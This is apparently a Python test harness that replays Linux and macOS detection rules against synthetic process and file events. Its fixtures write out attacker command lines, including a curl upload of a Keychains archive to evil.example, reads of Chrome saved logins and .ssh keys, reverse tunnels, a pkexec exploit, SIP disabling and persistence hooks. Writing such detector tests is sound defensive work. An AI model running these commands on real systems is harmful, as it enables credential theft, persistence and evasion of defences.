"""Replay Chapter 5 Linux and macOS depth detections."""

import argparse
from pathlib import Path

from advanced_negatives import lib
from windows_correlations import check_cases

CASES = {
    "proc_creation_lnx_tunneling_tools": [
        (
            "chisel client launched",
            [
                {
                    "Image": "/tmp/chisel",
                    "CommandLine": "/tmp/chisel client 198.51.100.5:8000 R:socks",
                }
            ],
            1,
        ),
        (
            "cloudflared quick tunnel",
            [
                {
                    "Image": "/usr/local/bin/cloudflared",
                    "CommandLine": "cloudflared tunnel --url http://127.0.0.1:8080",
                }
            ],
            1,
        ),
        (
            "www-data ssh remote forward",
            [
                {
                    "Image": "/usr/bin/ssh",
                    "CommandLine": "ssh -N -R 8080:127.0.0.1:80 user@198.51.100.5",
                    "User": "www-data",
                }
            ],
            1,
        ),
    ],
    "file_event_lnx_autostart_motd_pkg_persistence": [
        (
            "XDG autostart desktop file written",
            [
                {
                    "Image": "/usr/bin/bash",
                    "TargetFilename": "/home/alice/.config/autostart/upd.desktop",
                }
            ],
            1,
        ),
        (
            "APT hook written by python3",
            [{"Image": "/usr/bin/python3", "TargetFilename": "/etc/apt/apt.conf.d/99backdoor"}],
            1,
        ),
    ],
    "proc_creation_lnx_at_anacron_job": [
        ("at job submitted", [{"Image": "/usr/bin/at", "CommandLine": "at now + 1 minute"}], 1),
    ],
    "proc_creation_lnx_ld_preload_cli_user_writable": [
        (
            "LD_PRELOAD from /dev/shm",
            [
                {
                    "Image": "/usr/bin/env",
                    "CommandLine": "env LD_PRELOAD=/dev/shm/hook.so /usr/bin/id",
                }
            ],
            1,
        ),
    ],
    "proc_creation_lnx_pkexec_env_exploit": [
        (
            "pkexec GCONV_PATH exploit",
            [{"Image": "/usr/bin/pkexec", "CommandLine": "pkexec GCONV_PATH=/tmp/x CHARSET=UTF-8"}],
            1,
        ),
    ],
    "proc_creation_lnx_process_memory_scraping": [
        ("gcore dumping PID", [{"Image": "/usr/bin/gcore", "CommandLine": "gcore 1234"}], 1),
        (
            "cat reading /proc/1234/environ",
            [{"Image": "/usr/bin/cat", "CommandLine": "cat /proc/1234/environ"}],
            1,
        ),
    ],
    "file_event_lnx_resolver_hosts_ca_tamper": [
        (
            "bash modifying /etc/hosts",
            [{"Image": "/usr/bin/bash", "TargetFilename": "/etc/hosts"}],
            1,
        ),
        (
            "custom CA added to anchors",
            [
                {
                    "Image": "/usr/bin/cp",
                    "TargetFilename": "/usr/local/share/ca-certificates/rogue.crt",
                }
            ],
            1,
        ),
    ],
    "proc_creation_lnx_archive_and_stage_secrets": [
        (
            "tar archiving .ssh into /tmp",
            [{"Image": "/usr/bin/tar", "CommandLine": "tar czf /tmp/s.tgz /home/deploy/.ssh"}],
            1,
        ),
    ],
    "proc_creation_lnx_hunting_network_scanning": [
        (
            "nmap subnet scan",
            [{"Image": "/usr/bin/nmap", "CommandLine": "nmap -sT 10.0.0.0/24"}],
            1,
        ),
        (
            "nc -zv port scan",
            [{"Image": "/usr/bin/nc.openbsd", "CommandLine": "nc -zv 10.0.0.5 22-445"}],
            1,
        ),
    ],
    "proc_creation_lnx_hunting_rmmod_or_timestomp": [
        ("rmmod unloading module", [{"Image": "/usr/sbin/rmmod", "CommandLine": "rmmod audit"}], 1),
        (
            "touch timestomping /var/www file",
            [
                {
                    "Image": "/usr/bin/touch",
                    "CommandLine": "touch -r /var/www/html/index.php /var/www/html/shell.php",
                }
            ],
            1,
        ),
    ],
    "proc_creation_macos_exec_from_world_writable": [
        (
            "unsigned binary run from mounted DMG volume",
            [
                {
                    "Image": "/Volumes/Installer/Install.app/Contents/MacOS/Install",
                    "CommandLine": "Install",
                    "IsPlatformBinary": False,
                }
            ],
            1,
        ),
        (
            "Team-ID signed binary run from mounted DMG volume",
            [
                {
                    "Image": "/Volumes/Installer/Install.app/Contents/MacOS/Install",
                    "CommandLine": "Install",
                    "IsPlatformBinary": False,
                    "TeamId": "ABCDE12345",
                }
            ],
            0,
        ),
    ],
    "proc_creation_macos_dmg_mount_staging": [
        (
            "quiet nobrowse attach from Downloads",
            [
                {
                    "Image": "/usr/bin/hdiutil",
                    "CommandLine": "hdiutil attach -nobrowse -quiet /Users/alice/Downloads/app.dmg",
                }
            ],
            1,
        ),
    ],
    "proc_creation_macos_stealer_archive_and_upload": [
        (
            "ditto archiving Keychains to /tmp",
            [
                {
                    "Image": "/usr/bin/ditto",
                    "CommandLine": "ditto -c -k /Users/alice/Library/Keychains /tmp/out.zip",
                }
            ],
            1,
        ),
        (
            "curl uploading /tmp archive",
            [
                {
                    "Image": "/usr/bin/curl",
                    "CommandLine": "curl -F file=@/tmp/out.zip https://evil.example/upload",
                }
            ],
            1,
        ),
    ],
    "proc_creation_macos_sqlite_credential_read": [
        (
            "sqlite3 reading Chrome Login Data",
            [
                {
                    "Image": "/usr/bin/sqlite3",
                    "CommandLine": (
                        "sqlite3 '/Users/alice/Library/Application Support/Google/Chrome"
                        "/Default/Login Data' 'select * from logins'"
                    ),
                }
            ],
            1,
        ),
    ],
    "proc_creation_macos_sip_or_bootargs_weakened": [
        ("csrutil disable", [{"Image": "/usr/bin/csrutil", "CommandLine": "csrutil disable"}], 1),
        (
            "nvram boot-args set",
            [
                {
                    "Image": "/usr/sbin/nvram",
                    "CommandLine": "nvram boot-args=amfi_get_out_of_my_way=1",
                }
            ],
            1,
        ),
    ],
    "proc_creation_macos_defaults_persistence_or_evasion": [
        (
            "LoginHook via defaults write",
            [
                {
                    "Image": "/usr/bin/defaults",
                    "CommandLine": "defaults write com.apple.loginwindow LoginHook /tmp/run.sh",
                }
            ],
            1,
        ),
    ],
    "proc_creation_macos_resolver_hosts_tamper": [
        (
            "networksetup setting rogue DNS",
            [
                {
                    "Image": "/usr/sbin/networksetup",
                    "CommandLine": "networksetup -setdnsservers Wi-Fi 198.51.100.53",
                }
            ],
            1,
        ),
        (
            "zsh appending to /etc/hosts",
            [
                {
                    "Image": "/bin/zsh",
                    "CommandLine": "zsh -c 'echo 127.0.0.1 edr.local >> /etc/hosts'",
                }
            ],
            1,
        ),
    ],
}


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--engine", required=True, type=Path)
    engine = parser.parse_args().engine.resolve()
    artifacts = {artifact.path.stem: artifact for artifact in lib.load_all_artifacts()}
    for name, cases in CASES.items():
        artifact = artifacts[name]
        negatives = [
            (entry["reason"], [entry["fields"]], 0)
            for entry in artifact.meta["rustinel"]["negatives"]
        ]
        check_cases(engine, artifact, cases + negatives)


if __name__ == "__main__":
    main()
